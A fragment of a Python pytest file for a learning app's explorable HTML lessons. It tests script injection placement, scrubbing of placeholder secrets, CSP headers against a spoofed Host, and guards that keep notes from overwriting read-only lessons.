    author_script_end = rendered.index("</script>", rendered.index("var marker = '</body>'"))
    bridge_pos = rendered.index('<script data-cp-bridge="1">(function(){')
    assert bridge_pos > author_script_end, "bridge script must NOT be injected inside JS string literal '</body>'"
    assert "if(!e.isTrusted)return;" in rendered

    # P1-7: ADR 0013 secret scrubbing & source-anchor stripping on html_explorable preserves valid JS syntax
    secret_html = (
        "<!doctype html><html><head><title>Secret Test</title></head><body>"
        "<section id='s1'><h2>章节一</h2><p>API key sk-proj-abcdefghijklmnopqrstuvwxyz123456 不可泄露。"
        + ("说明正文补充。" * 18)
        + "</p></section>"
        "<section id='s2'><h2>章节二</h2><p>JWT eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijk123456 同样脱敏。"
        + ("工程说明补充。" * 18)
        + "</p></section>"
        '<details class="source-anchor"><summary>源码锚点</summary><ul><li>secret_repo/core.py:12</li></ul></details>'
        "<script>(function(){ const tokenBudget = 4096; const hitRate = 0.8; return tokenBudget + hitRate; })();</script>"
        "</body></html>"
    )
    sanitized = sanitize_lesson_for_cloud_policy(
        {
            "external_key": "sec_html",
            "title": "Lesson with ghp_1234567890abcdef1234567890",
            "content_format": "html_explorable",
            "body_html": secret_html,
            "cards": [
                {"external_card_key": "c1", "question": "Q sk-live-abcdef1234567890abcd", "answer": "A", "knowledge_point": "KP"},
                {"external_card_key": "c2", "question": "Q2", "answer": "A2", "knowledge_point": "KP2"},
            ],
        },
        source_disclosure_allowed=False,
    )
    assert "sk-proj-" not in sanitized["body_html"]
    assert "eyJhbGciOiJIUzI1NiJ9" not in sanitized["body_html"]
    assert "secret_repo/core.py" not in sanitized["body_html"]
    assert "ghp_1234567890" not in sanitized["title"]
    assert "sk-live-" not in sanitized["cards"][0]["question"]
    assert "const tokenBudget = 4096;" in sanitized["body_html"]
    assert validate_explorable_lesson(sanitized)["ok"] is True

    # P2: Pure-Python JS bracket fallback tolerates JS regex literals containing quotes/parens
    assert _check_js_brackets_python(r"const re = /['\")]/g; const ok = (a / b) + 1;") is None

    # P2: Section fallback ID deduplication avoids colliding with explicit act-2
    dedup_html = assemble_explorable_html_from_spec({
        "title": "Dedup",
        "sections": [
            {"id": "act-2", "title": "First", "body_html": "<p>A</p>"},
            {"id": "bad id!", "title": "Second", "body_html": "<p>B</p>"},
        ],
    })
    assert dedup_html.count('id="act-2"') == 1
    assert 'id="act-3"' in dedup_html

    # P2: Spoofed Host: localhost from public IP must NOT widen frame-ancestors
    spoofed_hdrs = build_explorable_response_headers(request_host="localhost:8000", client_host="203.0.113.5")
    assert "localhost:5173" not in spoofed_hdrs["Content-Security-Policy"]
    local_hdrs = build_explorable_response_headers(request_host="localhost:8000", client_host="127.0.0.1")
    assert "http://localhost:5173" in local_hdrs["Content-Security-Policy"]


@pytest.mark.asyncio
async def test_db_note_jobs_and_voice_notes_block_overwriting_html_explorable(db_session):
    from fastapi import HTTPException

    from app.domains.study import notes as study_notes_domain
    from app.domains.study.curriculum.importer import CurriculumLessonIn, import_curriculum_items
    from app.domains.study.voice.companion_notes import VoiceCompanionNoteError, finish_voice_companion_note
    from app.models import StudyMessage, StudySession, Workspace

    ws = Workspace(slug="html-readonly-guard-ws", name="HTML Readonly Guard WS")
    db_session.add(ws)
    await db_session.flush()

    imp = await import_curriculum_items(
        db_session,
        ws,
        [
            CurriculumLessonIn(
                external_key="guard_html_lesson",
                title="Guard HTML",
                content_format="html_explorable",
                body_html=SAMPLE_EXPLORABLE_HTML,
                cards=[],
            )
        ],
    )
    note_id = imp["items"][0]["note_id"]

    sess = StudySession(workspace_id=ws.id, title="Guard Session", status="active")
    db_session.add(sess)
    await db_session.flush()
    db_session.add_all([
        StudyMessage(session_id=sess.id, request_id="req-m1", role="user", action="ask", content="什么是前缀缓存？", status="completed"),
        StudyMessage(session_id=sess.id, request_id="req-m2", role="assistant", action="ask", content="前缀缓存按 Token 顺序复用 KV。", status="completed"),
    ])
    await db_session.flush()

    with pytest.raises(HTTPException) as exc_note:
        await study_notes_domain.enqueue(
            db_session,
            ws.id,
            sess.id,
            "req-guard-1",
            note_id,
        )
    assert exc_note.value.status_code == 409

    with pytest.raises(VoiceCompanionNoteError) as exc_voice:
        await finish_voice_companion_note(
            db_session,
            ws.id,
            sess.id,
            request_id="req-voice-guard-1",
            note_id=note_id,
        )
    assert exc_voice.value.status_code == 409
    assert exc_voice.value.code == "EXPLORABLE_HTML_READONLY"



